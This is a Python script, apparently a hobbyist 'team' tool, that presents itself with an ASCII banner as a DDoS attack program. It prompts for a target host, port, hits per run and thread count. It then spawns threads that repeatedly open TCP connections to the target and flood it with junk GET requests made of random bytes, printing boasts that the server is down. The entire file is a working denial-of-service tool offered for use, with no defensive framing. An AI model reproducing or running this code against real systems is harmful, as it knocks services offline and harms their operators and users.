import socket
import threading
import random
import time
import os

from threading import Thread

os.system("clear")

class ConsoleColors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    BOLD = '\033[1m'

print(ConsoleColors.FAIL + '''
      
 ██████╗░██████╗░░█████╗░░██████╗
██╔══██╗██╔══██╗██╔══██╗██╔════╝
██║░░██║██║░░██║██║░░██║╚█████╗░
██║░░██║██║░░██║██║░░██║░╚═══██╗
██████╔╝██████╔╝╚█████╔╝██████╔╝
╚═════╝░╚═════╝░░╚════╝░╚═════╝░

┏━━━┳━━━┓╋╋┏━━━┓
┗┓┏┓┣┓┏┓┃╋╋┃┏━┓┃
╋┃┃┃┃┃┃┃┣━━┫┗━━┓
╋┃┃┃┃┃┃┃┃┏┓┣━━┓┃
┏┛┗┛┣┛┗┛┃┗┛┃┗━┛┃
┗━━━┻━━━┻━━┻━━━┛
┏━━━┓┏┓╋┏┓╋╋╋╋╋╋┏┓
┃┏━┓┣┛┗┳┛┗┓╋╋╋╋╋┃┃
┃┃╋┃┣┓┏┻┓┏╋━━┳━━┫┃┏┓
┃┗━┛┃┃┃╋┃┃┃┏┓┃┏━┫┗┛┛
┃┏━┓┃┃┗┓┃┗┫┏┓┃┗━┫┏┓┓
┗┛╋┗┛┗━┛┗━┻┛┗┻━━┻┛┗┛ 

                 TEAM ZANDYA TNIK KOOL

      ╔══════════════════════════════════╗   
      ║   Dev HOSSAM </>                   ║
      ╚══════════════════════════════════╝
''')

def getport():
    try:
        return int(input(ConsoleColors.BOLD + ConsoleColors.OKGREEN + "Port:\r\n"))
    except ValueError:
        print(ConsoleColors.BOLD + ConsoleColors.WARNING + "ERROR Port must be a number, set to default: 80")
        return 80

host = input(ConsoleColors.BOLD + ConsoleColors.OKBLUE + "Host:\r\n")
port = getport()
speedPerRun = int(input(ConsoleColors.BOLD + ConsoleColors.HEADER + "Hits Per Run:\r\n"))
threads = int(input(ConsoleColors.BOLD + ConsoleColors.WARNING + "Thread Count:\r\n"))

ip = socket.gethostbyname(host)
bytesToSend = os.urandom(2450)

class Count:
    packetCounter = 0 

def goForDosThatThing():
    while True:
        try:
            dosSocket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            dosSocket.connect((ip, port))
            for _ in range(speedPerRun):
                try:
                    request = b"GET " + bytesToSend + b" HTTP/1.1\r\n"
                    dosSocket.send(request)
                    dosSocket.sendto(request, (ip, port))
                    Count.packetCounter += 1
                    print(ConsoleColors.BOLD + ConsoleColors.OKGREEN +
                          f"-----< PACKET {ConsoleColors.FAIL}{Count.packetCounter}{ConsoleColors.OKGREEN} SENT AT: {ConsoleColors.FAIL}{time.strftime('%d-%m-%Y %H:%M:%S', time.gmtime())}{ConsoleColors.OKGREEN} >-----")
                except socket.error:
                    print(ConsoleColors.WARNING + "SERVER DOWN BY TEAM ZANDYA!!!!!!")
            dosSocket.close()
        except socket.error:
            print(ConsoleColors.WARNING + "SERVER DOWN BY TEAM  ZANDYA!!!!!!")
        except KeyboardInterrupt:
            print(ConsoleColors.BOLD + ConsoleColors.FAIL + "\n[-] Canceled by user")
            break

try:
    print(ConsoleColors.BOLD + ConsoleColors.OKBLUE + "\n")
    for percent in [0, 25, 50, 75, 100]:
        color = ConsoleColors.OKGREEN if percent <= 25 else ConsoleColors.WARNING if percent < 100 else ConsoleColors.FAIL
        print(ConsoleColors.BOLD + color + f"TEAM ZANDYA BDA YNIK F SERVER {percent}%")
        time.sleep(1)

    for _ in range(threads):
        Thread(target=goForDosThatThing).start()

except KeyboardInterrupt:
    print(ConsoleColors.BOLD + ConsoleColors.FAIL + "\n[-] Canceled by user")